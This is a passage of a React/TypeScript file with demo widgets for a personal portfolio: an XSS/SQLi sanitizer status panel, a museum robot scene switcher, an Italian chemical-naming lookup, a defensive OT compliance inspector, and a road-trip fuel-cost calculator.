            XSS vector: <strong className={hasXss ? 'text-rose-500' : 'text-emerald-500'}>{hasXss ? 'DETECTED → ESCAPED' : 'None'}</strong>
          </div>
          <div className="text-[var(--fg-muted)]">
            SQLi vector: <strong className={hasSqli ? 'text-rose-500' : 'text-emerald-500'}>{hasSqli ? 'DETECTED → BOUND PARAM' : 'None'}</strong>
          </div>
          <div className="text-[var(--fg-muted)]">
            Token guard: <strong className="text-[var(--accent)]">One-Time CSRF Valid</strong>
          </div>
        </div>

        <div className="p-3.5 rounded-xl bg-[var(--bg-code)] text-slate-200 space-y-2 overflow-hidden">
          <div className="text-[10px] uppercase text-slate-400">Safe Rendered Escaped Output</div>
          <div className="text-emerald-300 break-all">{sanitized || '(empty)'}</div>
          <div className="text-[10px] text-sky-300/90 pt-1 border-t border-slate-700">
            SQL: INSERT INTO crushbox (token, body) VALUES (?, ?)
          </div>
        </div>
      </div>
    </div>
  );
};

/* =========================================================================
   6. NAOPOINT — HUMANOID ROBOT MUSEUM ORCHESTRATOR
   ========================================================================= */

const NAO_SCENES = [
  { id: 'welcome', label: 'Museum Welcome', tv: 'Civico Museo Setificio Monti — Intro', holo: '3D Silk Cocoon', speech: 'Benvenuti al Museo Setificio Monti!' },
  { id: 'loom', label: 'Silk Loom Tour', tv: '19th-Century Spinning Wheel Blueprint', holo: 'Rotating Bobbin', speech: 'Ecco come funzionava il torcitoio da seta.' },
  { id: 'quiz', label: 'Interactive Quiz', tv: 'Multiple-Choice Visitor Poll', holo: 'Trophy Pulse', speech: 'Tocca il mio sensore sulla testa per rispondere!' },
];

export const NaoPointLab: React.FC = () => {
  const [sceneIdx, setSceneIdx] = useState(0);
  const scene = NAO_SCENES[sceneIdx];

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap gap-2">
        {NAO_SCENES.map((s, idx) => (
          <button
            key={s.id}
            type="button"
            onClick={() => setSceneIdx(idx)}
            className={`px-3 py-1.5 rounded-lg text-xs font-semibold border transition cursor-pointer ${
              idx === sceneIdx
                ? 'bg-[var(--accent)] text-white border-[var(--accent)]'
                : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)]'
            }`}
          >
            {s.label}
          </button>
        ))}
      </div>

      <div className="grid sm:grid-cols-2 gap-2.5 font-mono text-xs">
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="text-[10px] text-[var(--accent)] font-bold flex items-center gap-1">
            <Radio className="w-3 h-3" /> NaoPoint/Controller (Offline LAN)
          </div>
          <p className="mt-1.5 text-[var(--fg)] font-sans text-xs">
            🤖 NAO says: <em>&ldquo;{scene.speech}&rdquo;</em>
          </p>
        </div>
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="text-[10px] text-[var(--accent)] font-bold">NaoPoint/TvScreen</div>
          <p className="mt-1.5 text-[var(--fg)]">{scene.tv}</p>
        </div>
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="text-[10px] text-[var(--accent-warm)] font-bold">NaoPoint/Hologram</div>
          <p className="mt-1.5 text-[var(--fg)]">Projection: {scene.holo}</p>
        </div>
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="text-[10px] text-emerald-600 dark:text-emerald-300 font-bold">NaoPoint/FlaskRequest</div>
          <p className="mt-1.5 text-[var(--fg-muted)]">POST /scene/{scene.id} → 200 OK (LAN)</p>
        </div>
      </div>
    </div>
  );
};

/* =========================================================================
   7. NOMENCLATURES — ITALIAN CHEMICAL NAMING LOOKUP
   ========================================================================= */

const COMPOUNDS = [
  { formula: 'H2SO4', trad: 'Acido solforico', iupac: 'Acido tetraossosolforico (VI)', stock: 'Acido solforico (VI)' },
  { formula: 'Fe2O3', trad: 'Ossido ferrico', iupac: 'Triossido di diferro', stock: 'Ossido di ferro (III)' },
  { formula: 'FeO', trad: 'Ossido ferroso', iupac: 'Monossido di ferro', stock: 'Ossido di ferro (II)' },
  { formula: 'NaCl', trad: 'Cloruro di sodio', iupac: 'Monocloruro di sodio', stock: 'Cloruro di sodio' },
  { formula: 'CO2', trad: 'Anidride carbonica', iupac: 'Diossido di carbonio', stock: 'Ossido di carbonio (IV)' },
  { formula: 'Ca(OH)2', trad: 'Idrossido di calcio', iupac: 'Diidrossido di calcio', stock: 'Idrossido di calcio' },
  { formula: 'HNO3', trad: 'Acido nitrico', iupac: 'Acido triossonitrico (V)', stock: 'Acido nitrico (V)' },
];

export const NomenclaturesLab: React.FC = () => {
  const [idx, setIdx] = useState(0);
  const current = COMPOUNDS[idx];

  useEffect(() => {
    // keeps state valid
  }, [idx]);

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap gap-1.5">
        {COMPOUNDS.map((c, i) => (
          <button
            key={c.formula}
            type="button"
            onClick={() => setIdx(i)}
            className={`px-3 py-1.5 rounded-lg font-mono text-xs border cursor-pointer ${
              i === idx
                ? 'bg-[var(--accent)] text-white border-[var(--accent)] font-bold'
                : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)]'
            }`}
          >
            {c.formula}
          </button>
        ))}
      </div>

      <div className="grid sm:grid-cols-3 gap-2.5">
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="font-mono text-[10px] uppercase text-[var(--fg-soft)]">Tradizionale</div>
          <div className="font-semibold text-sm text-[var(--fg)] mt-1">{current.trad}</div>
        </div>
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="font-mono text-[10px] uppercase text-[var(--fg-soft)]">IUPAC</div>
          <div className="font-semibold text-sm text-[var(--fg)] mt-1">{current.iupac}</div>
        </div>
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="font-mono text-[10px] uppercase text-[var(--fg-soft)]">Stock</div>
          <div className="font-semibold text-sm text-[var(--fg)] mt-1">{current.stock}</div>
        </div>
      </div>
    </div>
  );
};

/* =========================================================================
   8. TALONIS — NON-DESTRUCTIVE OT GUARDRAIL & COMPLIANCE INSPECTOR
   ========================================================================= */

const OT_PROFILES = [
  {
    id: 'modbus',
    protocol: 'Modbus TCP (Port 502)',
    asset: 'Substation PLC-04 · Read-Only Mirror',
    mitre: 'MITRE ATT&CK ICS · T0855 (Unauthorized Command Message)',
    controls: ['NIS2 Art. 21 (D.Lgs. 138/2024)', 'IEC 62443-3-3 SR 3.1', 'EU CRA Annex I'],
    finding: 'Unauthenticated coil-write path reachable from IT maintenance VLAN — validated passively without touching live PLC.',
  },
  {
    id: 'iec61850',
    protocol: 'IEC 61850 (MMS / GOOSE)',
    asset: 'Energy Grid Protection Relay · FAT/SAT Bench',
    mitre: 'MITRE ATT&CK ICS · T0830 (Adversary-in-the-Middle)',
    controls: ['NIS2 Supply-Chain Audit', 'IEC 62443-4-2 CR 4.1', 'IEC 62351 Auth'],
    finding: 'Unsigned GOOSE frame multicast window verified inside isolated FAT/SAT staging rack under deterministic scope lock.',
  },
  {
    id: 'iec104',
    protocol: 'IEC 60870-5-104 (Port 2404)',
    asset: 'SCADA RTU Telemetry Gateway',
    mitre: 'MITRE ATT&CK ICS · T0869 (Standard Application Layer Protocol)',
    controls: ['NIS2 Incident Readiness', 'IEC 62443-3-3 SR 5.1', 'EU CRA Reporting'],
    finding: 'Cleartext SCADA telemetry segment flagged for TLS wrapper & unidirectional zone segmentation.',
  },
];

export const TalonisLab: React.FC = () => {
  const [protoIdx, setProtoIdx] = useState(0);
  const [killSwitchArmed, setKillSwitchArmed] = useState(true);
  const profile = OT_PROFILES[protoIdx];

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="flex flex-wrap gap-1.5">
          {OT_PROFILES.map((p, i) => (
            <button
              key={p.id}
              type="button"
              onClick={() => setProtoIdx(i)}
              className={`px-2.5 py-1 rounded-lg font-mono text-xs border transition cursor-pointer ${
                i === protoIdx
                  ? 'bg-[var(--btn-bg)] text-white border-[var(--btn-bg)] font-semibold'
                  : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)] hover:text-[var(--fg)]'
              }`}
            >
              {p.protocol.split(' (')[0]}
            </button>
          ))}
        </div>

        <button
          type="button"
          onClick={() => setKillSwitchArmed((v) => !v)}
          className={`inline-flex items-center gap-1.5 px-3 py-1 rounded-lg font-mono text-[11px] font-bold border cursor-pointer ${
            killSwitchArmed
              ? 'bg-emerald-500/15 text-emerald-600 dark:text-emerald-300 border-emerald-500/35'
              : 'bg-rose-500/15 text-rose-600 dark:text-rose-300 border-rose-500/40'
          }`}
        >
          <Lock className="w-3 h-3" />
          {killSwitchArmed ? 'SAFE GUARDRAILS: ARMED' : 'KILL-SWITCH TRIGGERED (HALTED)'}
        </button>
      </div>

      {/* Guardrail Status Pills */}
      <div className="grid grid-cols-2 sm:grid-cols-4 gap-2 font-mono text-[10px]">
        {[
          { label: 'Execution', value: '100% On-Prem' },
          { label: 'Telemetry', value: 'Zero Outbound' },
          { label: 'Mode', value: 'Passive / FAT-SAT' },
          { label: 'AI Boundary', value: 'Deterministic Gate' },
        ].map((g) => (
          <div
            key={g.label}
            className="p-2.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]"
          >
            <div className="text-[var(--fg-soft)] uppercase">{g.label}</div>
            <div className="font-bold text-[var(--fg)] mt-0.5">{g.value}</div>
          </div>
        ))}
      </div>

      <div className="rounded-xl bg-[var(--bg-code)] text-slate-200 p-4 font-mono text-xs space-y-2">
        <div className="flex flex-wrap items-center justify-between gap-2 text-[11px]">
          <span className="text-sky-300 font-bold">{profile.protocol}</span>
          <span className="text-slate-400">{profile.asset}</span>
        </div>
        {killSwitchArmed ? (
          <>
            <div className="text-amber-300 text-[11px]">{profile.mitre}</div>
            <p className="text-slate-300 font-sans text-xs leading-relaxed m-0">{profile.finding}</p>
            <div className="pt-2 border-t border-slate-800 flex flex-wrap gap-1.5">
              {profile.controls.map((c) => (
                <span
                  key={c}
                  className="px-2 py-0.5 rounded bg-emerald-500/15 text-emerald-300 border border-emerald-500/30 text-[10px]"
                >
                  ✓ {c}
                </span>
              ))}
            </div>
          </>
        ) : (
          <p className="text-rose-300 text-xs m-0">
            [HALT] Deterministic non-AI kill-switch engaged — all active probes immediately terminated before leaving the safety boundary.
          </p>
        )}
      </div>
    </div>
  );
};

/* =========================================================================
   9. PACKRON — MINI ROAD-TRIP ROUTE & COST PREVIEW
   ========================================================================= */

const PACKRON_ROUTES = [
  {
    id: 'alps',
    name: 'Milan → Lake Como → St. Moritz',
    km: 192,
    tollsEur: 14,
    stops: ['Milano', 'Varenna (Lake Como)', 'Chiavenna', 'Maloja Pass', 'St. Moritz'],
  },
  {
    id: 'liguria',
    name: 'Milan → Genoa → Cinque Terre',
    km: 245,
    tollsEur: 22,
    stops: ['Milano', 'Genova Porto Antico', 'Camogli', 'Monterosso al Mare'],
  },
  {
    id: 'nordic',
    name: 'Espoo → Fiskars → Turku',
    km: 168,
    tollsEur: 0,
    stops: ['Aalto Campus (Espoo)', 'Fiskars Village', 'Salo', 'Turku Castle'],
  },
];

export const PackrOnLab: React.FC = () => {
  const [routeIdx, setRouteIdx] = useState(0);
  const [consumption, setConsumption] = useState(6.2); // L / 100 km
  const [fuelPrice, setFuelPrice] = useState(1.82); // EUR / L

  const route = PACKRON_ROUTES[routeIdx];
  const liters = (route.km / 100) * consumption;
  const fuelCost = liters * fuelPrice;
  const totalEur = fuelCost + route.tollsEur;

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap gap-1.5">
        {PACKRON_ROUTES.map((r, i) => (
          <button
            key={r.id}
            type="button"
            onClick={() => setRouteIdx(i)}
            className={`px-3 py-1.5 rounded-lg text-xs font-semibold border transition cursor-pointer ${
              i === routeIdx
                ? 'bg-[var(--btn-bg)] text-white border-[var(--btn-bg)]'
                : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)] hover:text-[var(--fg)]'
            }`}
          >
            {r.name}
          </button>
        ))}
      </div>

      {/* Stops chain */}
      <div className="flex flex-wrap items-center gap-1.5 p-3 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
        {route.stops.map((stop, idx) => (
          <React.Fragment key={stop}>
            <span className="inline-flex items-center gap-1 px-2.5 py-1 rounded-lg bg-[var(--bg-elevated)] border border-[var(--border)] text-xs font-medium text-[var(--fg)]">
              <MapPin className="w-3 h-3 text-[var(--accent)]" />
              {stop}
            </span>
            {idx < route.stops.length - 1 && (
              <span className="font-mono text-xs text-[var(--fg-soft)]">→</span>
            )}
          </React.Fragment>
        ))}
      </div>

      <div className="grid sm:grid-cols-3 gap-3 items-center">
        <label className="p-3 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)] text-xs space-y-1">
          <span className="block font-mono text-[10px] uppercase text-[var(--fg-soft)]">
            Consumption (L/100km): <strong className="text-[var(--fg)]">{consumption.toFixed(1)}</strong>
          </span>
          <input
            type="range"
            min="3.5"
            max="12"
            step="0.1"
            value={consumption}
            onChange={(e) => setConsumption(Number(e.target.value))}
            className="w-full accent-[var(--accent)]"
          />
        </label>

        <label className="p-3 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)] text-xs space-y-1">
          <span className="block font-mono text-[10px] uppercase text-[var(--fg-soft)]">
            Fuel (€/L): <strong className="text-[var(--fg)]">€{fuelPrice.toFixed(2)}</strong>
          </span>
          <input
            type="range"
            min="1.3"
            max="2.4"
            step="0.02"
            value={fuelPrice}
            onChange={(e) => setFuelPrice(Number(e.target.value))}
            className="w-full accent-[var(--accent)]"
          />
        </label>

        <div className="p-3 rounded-xl bg-[var(--accent-soft)] border border-[var(--accent)]/35 font-mono">
          <div className="text-[10px] uppercase text-[var(--fg-soft)]">
            {route.km} km · Tolls €{route.tollsEur}
          </div>
          <div className="text-lg font-bold text-[var(--accent)] mt-0.5">
            ≈ €{totalEur.toFixed(2)}
          </div>
        </div>
      </div>

      <div className="flex items-center justify-between gap-2 text-xs text-[var(--fg-muted)]">
        <span>Want full Gemini AI itinerary editing, Leaflet maps &amp; PDF export?</span>
        <a
          href="https://packron.vercel.app/en"
          target="_blank"
          rel="noopener noreferrer"
          className="inline-flex items-center gap-1 font-semibold text-[var(--accent)] hover:underline shrink-0"
        >
          Try PackrOn live
          <ExternalLink className="w-3.5 h-3.5" />
        </a>
      </div>
    </div>
  );
};
